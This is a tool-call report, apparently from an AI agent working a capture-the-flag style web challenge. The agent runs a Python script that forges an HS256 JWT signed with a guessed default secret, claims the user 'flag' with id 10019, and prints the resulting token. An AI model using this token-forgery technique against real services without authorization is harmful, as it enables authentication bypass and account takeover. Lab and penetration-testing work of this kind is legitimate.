# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3MplvMwKZs8KiNktzxFGdonscjU
- **Identifier**: forge_jwt_with_key

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: 0,1
accepted_exit_codes: ""
command: |-
    python3 - <<'EOF'
    import hmac, hashlib, base64, json

    def b64(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
    key = b'your_secret_key'
    hdr = b64(json.dumps({'alg':'HS256','typ':'JWT'},separators=(',',':')).encode())
    payload = b64(json.dumps({'username':'flag','user_id':10019,'user_type':'customer'},separators=(',',':')).encode())
    msg = f'{hdr}.{payload}'.encode()
    sig = b64(hmac.new(key, msg, hashlib.sha256).digest())
    print(f'{hdr}.{payload}.{sig}')
    EOF
runtime_id: 79007847-7bc7-48c8-82df-280a5bbb0186
shell: ""
timeout: 15
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0,
    1
  ],
  "duration_ms": 34,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 15 seconds timeout
[info] Stdout(stream):
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImZsYWciLCJ1c2VyX2lkIjoxMDAxOSwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.71PgzQRliTuA7sq64iVmuh_rGduvIg8x67v8aOWeKGI

[info] Process observation complete in 34ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/37_bash_forge_jwt_with_key/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/37_bash_forge_jwt_with_key/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/37_bash_forge_jwt_with_key/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/37_bash_forge_jwt_with_key/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/37_bash_forge_jwt_with_key/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/37_bash_forge_jwt_with_key/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/37_bash_forge_jwt_with_key/manifest.json)
